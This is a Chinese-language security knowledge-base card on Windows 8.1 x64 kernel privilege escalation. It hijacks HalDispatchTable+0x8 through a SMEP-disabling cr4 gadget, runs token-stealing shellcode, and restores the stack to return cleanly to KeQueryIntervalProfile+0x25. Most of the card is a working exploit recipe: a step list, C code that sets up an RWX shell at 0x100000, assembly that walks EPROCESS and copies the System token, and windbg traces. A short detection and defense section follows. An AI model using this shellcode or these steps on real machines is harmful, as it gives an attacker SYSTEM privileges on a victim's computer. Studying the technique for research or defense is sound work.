---
id: binary-pwn-kernel-haldispatchtable-kequeryintervalprofile-shellcode-return-restore
title: HalDispatchTable 钩子调用内核 shellcode 后的栈平衡与返回恢复：Win8.1 x64 用 sub rsp,0x30 对齐原调用栈并把 KeQueryIntervalProfile+0x25 压栈 ret，特权操作后原函数不蓝屏
type: scenario
domain: binary
path: binary/pwn/kernel
technique: haldispatchtable-kequeryintervalprofile-shellcode-return-restore
tags:
- windows
- kernel
- pwn
- haldispatchtable
- kequeryintervalprofile
- shellcode
- stack-balance
- token-stealing
- lpe
- win8.1
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-15'
verification:
  verified_by: V1281
  verified_at: '2026-12-15T01:47:22+08:00'
  notes: 已对照原文与 6 张图片核对：Win8.1 x64 HalDispatchTable+0x8 钩子（KiConfigureDynamicProcessor+0x40 mov cr4,rax; add rsp,28h; ret）、shellcode 的 sub rsp,30h 栈平衡、recoverAddr=ntbase+0x4c8f75（KeQueryIntervalProfile+0x25）、EPROCESS 偏移 0x2e0/0x2e8/0x348 及 windbg 单步栈布局均与原文一致；同文 Win10 gSharedInfo/RS2/RS3 路线已在库内 GDI 卡覆盖而 skip 合理。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-haldispatchtable-kequeryintervalprofile-shellcode-return-restore/
draft: false
kb_aliases:
- HalDispatchTable+0x8
- KeQueryIntervalProfile+0x25
- 内核 shellcode 堆栈平衡
- recoverAddr
- sub rsp,0x30 返回恢复
- Win8.1 提权 shellcode
- Write What Where 提权收尾
---

## 一句话结论

在已有任意内核写（Write-What-Where）的 Windows x64 提权里，把 `nt!HalDispatchTable+0x8` 钩向栈迁移 gadget（`mov cr4,rax; add rsp,0x28; ret`）再 `ret` 到用户分配到低地址的 shellcode 后，被劫持的 `KeQueryIntervalProfile` 调用点之后的执行链已被破坏：shellcode 完成 token 替换后必须用 `sub rsp,0x30` 把被 pivot 改偏的栈拉回原调用栈位置，再把已知的“下一句指令”地址 `nt!KeQueryIntervalProfile+0x25` 压栈并 `ret` 回去（地址预先写在 shellcode+0x44 的 recoverAddr 里），才能让原内核函数无缝继续执行、提权成功且不蓝屏。

## 原理

- **调用场景**：`nt!KeQueryIntervalProfile+0x1f` 处 `call qword ptr [nt!HalDispatchTable+0x8]`，正常时 +0x8 指向某个内核例程；攻击者已有任意写，可把它改成一段栈迁移 gadget（原文 Win8.1 x64 用 `nt!KiConfigureDynamicProcessor+0x40: mov cr4, rax; add rsp, 0x28; ret`），gadget 的 `ret` 从可控栈位置弹出用户态 RWX 地址 `0x100300`（`VirtualAlloc(0x100000, ..., PAGE_EXECUTE_READWRITE)`，先填 0x41），控制流进入内核态执行的 shellcode。
- **为什么需要返回恢复**：`call` 的正常返回路径应是返回到 `KeQueryIntervalProfile+0x25`（`test eax,eax`，即 Hook 调用的下一句），但走 gadget 后的栈已被 `add rsp,0x28; ret` 挪动，直接往后执行或随便 `jmp` 回去都会让 `KeQueryIntervalProfile` 后续的 `add rsp,0x48; ret` 取错返回地址而蓝屏。所以 shellcode 必须自己“模拟这次 call 的返回”。
- **栈平衡的推导（原文单步）**：在 windbg 下两个硬件断点（`ba e1 KiConfigureDynamicProcessor+0x40` 与 `ba e1 0x100300`，shellcode 里不能用 int3，会改栈平衡），`t` 单步到 gadget 的 `ret` 看 rsp→0x100300，进 shellcode 后 rsp=…9a8；再单步到 shellcode 结尾 `sub rsp,0x30` 后 rsp=…978，恰好是原 `call [HalDispatchTable+8]` 会压入返回地址的那个槽位——于是“`sub rsp,0x30` + 写 `[rsp]=KeQueryIntervalProfile+0x25` + `ret`”等价于那次 call 正常返回，rsp 回到 …980 与原函数预期一致。
- **recoverAddr**：构造 shellcode 时在 `0x100300+0x44` 写入 `ntoskrnlbase()+0x4c8f75`（即 `nt!KeQueryIntervalProfile+0x25` 的绝对地址，KASLR 下用泄露的 ntoskrnl 基址算）；shellcode 结尾 `mov rax, [该槽位]` 再 `mov [rsp], rax; ret`（原文汇编里先写成 0xaaaaaaaaaaaaaaaa 占位再回填）。
- **shellcode 主体（Win8.1 x64 偏移）**：`mov rax, gs:[188h]`（KTHREAD）→ `[rax+0x220]` 取当前进程 EPROCESS → 沿 `+0x2e8` ActiveProcessLinks 遍历、`+0x2e0` UniqueProcessId == 4 找 System → `[System.EPROCESS+0x348]` 取 Token 写回当前进程 `[rcx+0x348]`；随后 `sub rsp,0x30; mov [rsp], recover; ret`。
- **为什么可以不用 shellcode**：同一任意写原语在 Win10 上可以不走 HalDispatchTable，改用 gSharedInfo/Accelerator 泄露 Bitmap pvScan0 后纯用任意读写做 token 替换，免去栈平衡问题（该路线已在库内 GDI 卡覆盖，见“变体与关联”）。

## 触发条件

- 已有任意内核写/等价指针写原语（Write-What-Where），且能泄露 ntoskrnl 基址（KASLR）。
- Windows x64 版本允许用户态 RWX 页被 Ring0 执行（无 SMEP 或 SMEP 已被 gadget 的 `mov cr4, rax` 关闭，如 Win8.1 原文场景）；低地址 `VirtualAlloc(0x100000,…)` 可成功。
- 能确定 win 版本对应的 EPROCESS 偏移（Win8.1：UniqueProcessId 0x2e0 / ActiveProcessLinks 0x2e8 / Token 0x348；1703 实测量 Token 0x358）与 `KeQueryIntervalProfile`/`HalDispatchTable` 偏移。
- 可双机/内核调试以单步确认栈布局（不同 build 的偏移与栈布局可能变化）。

## 利用步骤

1. 用任意读写/泄露得到 ntoskrnl 基址与 `KeQueryIntervalProfile`、`HalDispatchTable` 地址；确认目标 build 的栈迁移 gadget（如 `KiConfigureDynamicProcessor+0x40`）。
2. 在低地址 `VirtualAlloc(0x100000, 0x1000, RWX)` 准备壳：填 0x41 后用 0x100300 放 shellcode，`*(uint64*)(0x100300+0x44) = ntbase + KeQueryIntervalProfile_offset + 0x25`。
3. 用任意写把 `HalDispatchTable+0x8` 改成 gadget 地址，并按 gadget 预期布置栈（使 `add rsp,0x28; ret` 弹出 0x100300）。
4. 触发 `NtQueryIntervalProfile`（或原文的调用入口）→ gadget → shellcode：token 替换（Win8.1 偏移 0x2e0/0x2e8/0x348）→ `sub rsp,0x30; mov rax, recover; mov [rsp], rax; ret` 返回 `KeQueryIntervalProfile+0x25`。
5. 原函数继续执行并正常返回，用户态 `whoami`/新进程验证 System 权限；如蓝屏则按 windbg 单步重新校准 `sub rsp` 的补偿量。

## PoC

原文 Win8.1 x64 的 shellcode 构造与壳（关键片段）：

```c
VOID ConstrutShellcode()
{
    VOID* shellAddr = (void*)0x100000;
    shellAddr = VirtualAlloc(shellAddr, 0x1000, MEM_RESERVE | MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    memset(shellAddr, 0x41, 0x1000);
    CopyMemory((VOID*)0x100300, ShellCode, 0x200);
    UINT64* recoverAddr = (UINT64*)((PBYTE)(0x100300) + 0x44);
    *(recoverAddr) = (DWORD64)ntoskrnlbase() + 0x4c8f75; // nt!KeQueryIntervalProfile+0x25
}
```

```asm
.code
ShellCode proc
    mov rax, gs:[188h]
    mov rax, [rax+220h]
    mov rcx, rax
    mov rdx, 4
findSystemPid:
    mov rax, [rax+2e8h]
    sub rax, 2e8h
    cmp [rax+2e0h], rdx
    jnz findSystemPid
    mov rdx, [rax+348h]
    mov [rcx+348h], rdx
    sub rsp,30h
    mov rax, 0aaaaaaaaaaaaaaaah      ; 回填为 nt!KeQueryIntervalProfile+0x25
    mov [rsp], rax
    ret
ShellCode endp
end
```

调试确认栈平衡（windbg 片段）：

```text
nt!KiConfigureDynamicProcessor+0x40: mov cr4,rax ; add rsp,28h ; ret
ba e1 00000000`00100300          ; 壳入口硬件断点
# 单步到 0x10033e sub rsp,30h，rsp 变为 0x27acf978 == 原 call 压返回地址的槽位
00000000`0010033e 4883ec30        sub     rsp,30h
00000000`00100342 48b875ff142103f8ffff mov rax,offset nt!KeQueryIntervalProfile+0x25
00000000`0010034c 48890424        mov     qword ptr [rsp],rax
00000000`00100350 c3              ret
```

## 变体与关联

- 同一 `Write-What-Where` 利用的其余部分已在库：
  - 泄露与任意读写原语（Win10 1607 起 gSharedInfo→aheList→pKernel + Accelerator table 对象重用、RS2 HMValidateHandle+lpszMenuName、RS3 Palette pFirstColor）见 [[binary-pwn-kernel-gdi-bitmap-palette-pvscan0-arbitrary-rw]]。
  - token 窃取通用原理见 [[binary-pwn-kernel-windows-shellcode-token-steal-eprocess]]；Win10 上可纯用任意读写替换 token，不必走 shellcode/栈平衡。
  - 内核 shellcode 返回调用链的其它恢复方式：[[binary-pwn-kernel-hevd-win7-x64-stack-overflow-ret2usr-return-restore]]（栈溢出 ret2usr 的寄存器/尾声恢复）、[[binary-pwn-kernel-windows-kernel-shellcode-return-trapframe-swapgs-sysret]]（TrapFrame+swapgs/sysret）。
- 变体：栈迁移 gadget（`add rsp,0x28; ret` 换成其它 add rsp 量）需相应调整 `sub rsp, 0x30` 补偿量；用 `mov cr4, rax` 同时关 SMEP 的做法在更现代版本会被 HVCI/KVA Shadow 限制；`recoverAddr` 也可直接硬编码（已知 build）。
- 边界：Win10 起 SMEP 默认开启，需要走 `mov cr4, rax` 关 SMEP 的 gadget 或改走纯任意读写路线；偏移随 build 变化；cr4 修改会触发一些缓解；原文 Win10 部分仅写思路（RS2/RS3 为“猜想”未实测）。

## 检测与防御

- 系统侧：保持 SMEP/SMAP/KASLR/HVCI 开启，限制 `HalDispatchTable` 所在页可写（内核只读数据/CR0 WP、PatchGuard 可告警）；Win10 的缓解（GdiSharedHandleTable 不再泄露指针等）按版本收紧。
- 检测：内核调试/转储中 `HalDispatchTable+0x8` 指向非内核地址或栈迁移 gadget；`nt!KeQueryIntervalProfile` 调用点后 `test eax,eax` 处执行流异常；EPROCESS.Token 被改为 System 且来源进程非系统；低地址 RWX VirtualAlloc（0x100000）与 `gs:[0x188]`、0x220/0x2e0/0x2e8 等常量序列的 shellcode 特征；CR4 被写入非预期值。
- 分析侧：复现时用 `u nt!KeQueryIntervalProfile` 确认 `call qword ptr [nt!HalDispatchTable+0x8]` 与 `+0x25` 下一条指令，核对该 build 的 EPROCESS 偏移后再构造 recoverAddr。
